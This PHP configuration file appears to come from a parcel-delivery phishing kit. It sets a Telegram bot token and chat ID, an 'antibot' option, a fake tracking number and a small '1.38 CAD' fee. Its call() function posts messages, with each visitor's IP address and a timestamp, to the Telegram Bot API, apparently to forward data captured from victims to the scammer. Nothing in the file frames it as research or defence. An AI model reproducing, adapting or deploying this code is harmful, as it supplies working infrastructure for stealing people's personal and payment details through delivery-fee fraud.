<?php 

$token = "8613162010:AAH4CW6nn9K77rNFmoROFq0lwuuNaqFHy4w";
$id = "8051155798";

// use antibot? yes|no
$antibot = "yes";



$track = "UK7720029497CA";
$amount = "1.38 CAD";


function call($msg){
    global $token;
    global $id;
    $info = "

/- MORE INFO -/
IP: ".$_SERVER['REMOTE_ADDR']."
TIME: ".date("m/d/Y h:i:sa");

    $c = curl_init('https://api.telegram.org/bot'.$token.'/sendMessage?chat_id='.$id.'&text='.urlencode($msg.$info));
    curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($c);
    curl_close($c);
    return $res;
}
 


?>